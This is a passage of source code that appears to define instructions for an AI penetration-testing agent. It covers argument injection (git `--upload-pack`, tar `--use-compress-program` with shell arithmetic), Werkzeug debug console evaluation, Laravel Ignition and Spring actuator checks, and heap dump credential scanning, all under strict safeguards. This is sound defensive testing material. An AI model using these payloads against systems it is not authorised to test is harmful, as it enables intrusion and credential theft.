shell reads it, so `;id` and commix find nothing. But a value that begins with `-` is read as an OPTION.
The proof: the program ACCEPTS a harmless option and REFUSES one that does not exist. No command, no
file, no callback.

**First.** The task names one field: test that field only, up to the final answer. It asks about options or
arguments: begin with steps 1 and 2 (6 requests), no crawl and no commix before them.

**Do not probe, record a lead:** a field whose value makes, changes, deletes or installs something
(a backup or export name, a new branch, a package), a form that sends mail or makes a new entry each
time, a value that is saved and used later.

**The pair.** Change this field only.

| Program | Accepted | Refused |
|---|---|---|
| curl, wget, tar, any other | `--version` | `--versiox` |
| ssh, ping, host | `-V` | `-Z` |
| ImageMagick, ffmpeg, java | `-version` | `-versiox` |
| git | `-h` | `-Z` |
| ping and wget of BusyBox | `-q` | `-Z` |

Both refused, and the answer names a program (`usage: git` or `fatal:`: git; `BusyBox`): step 1 again
with its line.

1. FOUR requests, each value twice: refused, accepted, accepted, refused.
2. Two more, without dashes: `version`, `versiox` (or `V`, `Z`). Compare the answers without the
   word itself.
3. Injectable: both accepted answers are alike, both refused answers are alike, the two differ, and step 2
   shows no such difference. When the page prints output, the accepted answer holds text you did not
   send. When only status or length differ, send four more: accepted, refused, refused,
   accepted. All eight must fit.
4. "Not shown", never "not possible": all dashed values get one answer; every dash is refused, also with
   the line of the named program; the word without dashes gets the accepted answer too; the page
   explains options.

**Shell or not.** Send two more: Q is the accepted value with `""` inside (`--ver""sion`, `-""V`), S is the
usual value, a space, the accepted value. Which act like the accepted value?
- Both: a shell reads it, go to 4A. 4A's signs do nothing (escaped): no shell, several arguments.
- Only Q: a shell, or quotes are removed: try 4A once, else no shell, one argument.
- Only S: no shell, several arguments. None: no shell, one argument. Send none of 4A's signs.

**Never send** an option that is not in these steps, nor its bare name (it takes the next argument as its
value), nor its name to a page that explains options. No value that makes the program read a file or call
another service: `file://`, `gopher://`, `@file`. Name from memory what its manual offers, as "possible, not
tested": curl `-o`, git `--upload-pack`.

**Limits.** 14 requests a field, 6 fields, one request a second.

**Record once**, by its own standard: `vulnerability_confirmed`, weakness `cmdi`, CWE-88, confidence
85 with program text in the answer, 70 with status or length only. Evidence: field, program, the answers of
steps 1 and 2, how often you sent each value, shell or not. The pair sent once, or no step 2: a lead.

**The end.** Recorded, and no shell: this field is finished, and a task that names it is ANSWERED, also when
it asks for a shell, a command or a file. No section "Argument injection: one command" below means
`RCE_AGGRESSIVE_PAYLOADS` is off: such a task ends now, action="complete", with what was shown and "a shell:
not tested, RCE_AGGRESSIVE_PAYLOADS=False". This wins over the general steps:
- "Read-only proofs" and the Levels are for a shell that runs your command. Here they allow nothing.
- "COMMIT", a recon budget, a change of phase or skill: the finding and this answer ARE the commit. Request
  no phase and try no other field for it.
"""


RCE_ARGUMENT_INJECTION_COMMAND = r"""
### Argument injection: one command (aggressive payloads are ON)

Only for a field that the section above confirmed and that NO shell reads, and only when the task asks
for a command or a shell.
The value gives the server's shell a product where a program name belongs. There is no such program: the
shell calculates, starts nothing, and its error names the number (`54173879: not found`). A and B are two
new random 4-digit numbers; the product must not stand in your request.

- git clone, fetch, ls-remote: `--upload-pack=$((A*B))`, when the next argument is a repository in a
  folder of the server.
- tar, when it packs without `-z` or `-j`: `--use-compress-program=$((A*B))||cat`. Keep the `cat`: without
  it tar leaves the application a broken archive. Put NO space in it: cut or split at a space, tar gives
  the files it packs to a shell, which runs them. A tar that unpacks answers `Cannot exec`: not shown.

git with an ssh address (`git@`, `ssh://`) runs the value on that OTHER machine: never. With http, or when
you do not know where the repository is: do not send it.

1. Send it, URL-encoded like any value. Add no space, `>`, `&` or `;` to it: a value that is cut behind a `>`
   writes a file. The product in the answer proves that a command can run. No product: "not shown", never
   "not possible".
2. Control: the option misspelled (`--upload-pakc=`, `--use-compress-progrom=`) must be refused, without
   the product.
No second command, no file, no shell, no option that sends data away. Other programs: name the option,
do not try it. Record `exploit_success` with the product, the option and the control.
Shown, not shown or another program: go on with **The end** of the section above. The switch is on here, so
the last words are "a shell: not opened, this skill stops at the product".
"""


RCE_SOAP_CLIENT_PROXY = r"""
## SOAP CLIENT WITH A CHOSEN ADDRESS (.NET Framework)

A .NET Framework application calls a web service through a generated proxy class. When the user can set
the address, the class also takes `file://` and WRITES the request body there, over a file that exists.

**Signals.** .NET (`.aspx`, `.asmx`, `System.Web` in an error) and a field for the address of a web
service. Use only a button that TESTS the address and does not save it. A form that saves it breaks the
connector: send nothing, record a lead.

**Proof without a write.** Three requests, one for each address, nothing else changes. RANDOM is
10 new random letters: no such folder exists and .NET creates none, so nothing is written.
1. A style sheet of the target that your own GET gets with 200. The class sends a POST: `The request failed
   with HTTP status 405`, or `Client found response content type of '...', but expected 'text/xml'`. A
   status that your GET gets too is no sign: classes that only read say the same. Then reload the page:
   if the old address is gone, put it back and stop.
2. `file:///RANDOM/x`: `Could not find a part of the path 'C:\RANDOM\x'` (`/RANDOM/x` on Mono).
3. Control, an unknown scheme: `zzz:///RANDOM/x` must get another error.

- 1 and 2, and 3 differs: confirmed.
- 2 without 1: the application only READS the address: `path_traversal` or `ssrf`, not this.
- 1 without 2: the application checks the address.
- One general error for all, or only a WSDL address is taken: a lead.

**Exactly three slashes and no drive letter.** Two or four slashes name another machine, and the server
would log in to it; with `C:` a Linux server creates a file. **Never** a folder that exists, not even
once: the file is overwritten BEFORE the error comes.

**Record once**, by its own standard: `vulnerability_confirmed`, weakness `path_traversal`, CWE-73,
confidence 80, the three answers, and "write not done, code execution not tested; code that itself reads
`file:` answers alike". 5 requests.

**The end** above holds here too, whatever the switch: no step of this prompt writes through this class,
and that is the reason for "a shell: not tested".
"""


RCE_ROUTE_EXPOSURE_CONSOLES = _escape("""
## DEBUG CONSOLES AND ENDPOINTS RECON FOUND

Recon's route exposure scan proved these by signature (`needs_agent_confirmation=false`).
Prove each console's real state and each endpoint's exposure, without exploiting it.

Every request to a console or endpoint here is a GET (or the one HEAD the table names):
the page fetch and, where allowed, the single evaluation. Never send a POST or an
OPTIONS to any of them, not even to probe which methods it accepts: its method support
is not part of the proof.

**Pull them:**
""" + _candidate_query(["debug_console", "debug_endpoint"], pending=False) + """

| Signature | Recipe | Proof | Never |
| --- | --- | --- | --- |
| Werkzeug debugger | curl the console page into a file; the script reads `EVALEX` and `EVALEX_TRUSTED` from the page's script block | `EVALEX = true` with `EVALEX_TRUSTED = false` is locked (it asks for a PIN): report "PIN-protected console" (exposed; the exploit is not attempted). Unlocked (EXPLOITATION phase), `EVALEX_TRUSTED = true`: ONE GET `<console URL>?__debugger__=yes&cmd=1%2B1&frm=<frm>&s=<SECRET>` with the page's `frm` and `SECRET`; `cmd` is the bare expression `1+1`, never `print(1+1)` or any other wrapper; its answer contains `2`. `SECRET` is the page's `SECRET = "..."` script variable (beside `EVALEX`, not a form field) and `frm` is `0` on the standalone console; the script reads `SECRET` from the saved file, never prints it, and sends nothing when it is missing | guess or compute a PIN; evaluate anything but `1+1` |
| Laravel Ignition | `GET /_ignition/health-check` | `"can_execute_commands": true`, plus the Ignition version when shown: "CVE-2021-3129 applicable" | POST `/_ignition/execute-solution`; any log-clear or phar chain |
| Symfony profiler | `GET /_profiler/latest` into a file | the profiler token page | follow a link to phpinfo with credentials |
| actuator env | curl `/actuator/env` into a file; the script counts property sources and the keys whose value is not masked (`******`) and looks secret | the counts | POST to `/actuator/env`, `/refresh`, `/restart`, `/shutdown`, or any jolokia URL |
| actuator heapdump | `HEAD /actuator/heapdump` | 200, octet-stream and a size | GET it, unless heapdump analysis is ENABLED |
| pprof / server-status | GET the index into a file | the signature | none |

A Werkzeug console's lock is `EVALEX_TRUSTED` and nothing else: `__debugger__`, the
word "console" and the PIN form's markup appear on unlocked pages too, so none of
them means locked.

The unlocked console's `1+1` is its proof, and it needs the EXPLOITATION phase: from
the informational phase, record the other proofs first, then request
`transition_phase` naming that one request, and send it once the operator approves.
It is exactly ONE GET: never a POST, an OPTIONS or a retry with other parameters, and
no method-support probe before or after it. If that one answer does not contain `2`,
whatever its status, record the console as unlocked with the evaluation unconfirmed and
stop there: a 400 ends the proof, it never means the request shape needs another try.

Record each with `vulnerability_confirmed` and its id. The `1+1` output is a SEPARATE
`exploit_success` entry with NO ids. Further exploitation follows this skill's own
rules above, unchanged.

**Settings for this part:**
- heapdump analysis: {heapdump_analysis}

When heapdump analysis is DISABLED: HEAD only on `/actuator/heapdump`, never a GET.
""" + _VALUES_IN_FILES + _RECORD_CONTRACT + _SAFETY_RULES).replace(
    "{{heapdump_analysis}}", "{heapdump_analysis}")

RCE_HEAPDUMP_ANALYSIS = """
## ANALYSE AN EXPOSED HEAP DUMP (enabled: switch on, data exfiltration allowed, sensitive data handling above "no access")

EXPLOITATION phase, kali-local. From the informational phase, record the console and
endpoint proofs first, then request `transition_phase` to exploitation naming this
step, and run it once the operator approves; do not complete the session with it
still pending.

1. A job_spawn job, `tool_name: execute_curl`, args
   `-s -o /tmp/rex-heap-<id>.hprof --max-filesize 536870912 '<url>'` (the 512 MiB cap
   protects the sandbox). Exactly one GET.
2. An execute_code script streams the file in chunks (never loading it whole), counts
   credential shapes (password / secret / token keys, JDBC URLs, AWS-key shapes,
   bearer tokens), prints the counts by kind only, then `os.remove`s the file and
   prints the `/tmp` listing filtered to `rex-heap-<id>` to prove the deletion.
3. Record the counts against the finding's id (`vulnerability_confirmed`); a
   credential is a separate `credential_found` with NO ids and no value.
"""


# Recon's injection point leads (INJECTION_POINT_SCAN_ENABLED only). PLAIN: never .format()ted.
from .injection_point_shared import (  # noqa: E402
    READING_THE_LEADS as _READING_THE_LEADS,
    RECORD_CONTRACT as _LEAD_RECORD_CONTRACT,
    breaks_section as _breaks_section,
    lead_query as _lead_query,
)

RCE_INJECTION_POINT_LEADS = """
## INJECTION LEADS (recon found fields that reach a template, a shell or a directory)

Recon's injection point scan sent a few harmless values to every known field and wrote a lead
(`source='injection_point_scan'`, `needs_agent_confirmation=true`, severity info) for each one
that reacted. Your job is to prove or reject those of the classes below.

**R0. When this applies.** Run query_graph for
`MATCH (v:Vulnerability {source:'injection_point_scan'}) WHERE v.injection_class IN ['template_injection','query_injection','ldap_injection'] RETURN count(v)`.
If there are none, say "recon's injection point scan has not run or found no such lead" and
continue with the workflow above. Never reuse a count from an earlier turn.

**R1. Pull the leads. They come BEFORE Step 2.**
""" + _lead_query(["template_injection", "query_injection", "ldap_injection"]) + _READING_THE_LEADS + """
### R2. Which of them are yours

- `template_injection`: yours only while the `template_injection` skill is off. When you can
  switch to that skill, leave these leads to it.
- `query_injection`: recon could not tell which engine reacts. Yours when the page looks like it
  runs a program (ping, lookup, convert, export, archive). A page that lists or searches data
  belongs to `sql_injection`: leave it to that skill while it is on.
- `ldap_injection`: yours only while `sql_injection` is off.

### R3. Proof standard

Send the request the page itself sends: same method, same other fields, only this field changed.
These proofs run no command of the operator's choosing, open no shell and need no listener.

| `class` | Proof |
| --- | --- |
| `template_injection` | NEW arithmetic, twice: put a multiplication of two numbers you pick in the wrapper of `payload` (for example `{{7919*6841}}`) and find the product in the answer, not the expression. Then name the engine: one expression only it answers, or its own error text. Code execution is NOT needed and not part of this proof |
| `query_injection` that is a shell | The product of two new numbers, computed by the shell: close the value as `payload` does and add `echo $((7919*6841))`. The product in the page is the proof |
| `ldap_injection` | A search by first letters that narrows: `a*` matches, `ab*` matches, `aq*` does not. At most 3 letters |

**Never a proof, however often it repeats:** an error page or a 500, a slow answer, a different
length, the expression printed back unchanged. A product the browser computed is a script in the
page, not a template on the server: read the raw answer with curl.

### R4. Record, then verify
""" + _LEAD_RECORD_CONTRACT + """
Use `weakness: "ssti"` for a template, `"cmdi"` for a shell and `"other"` for LDAP. The proof ends
the lead. Anything beyond it follows this skill's own workflow, phases and settings above.
""" + _breaks_section(["template_error", "directory_error"])
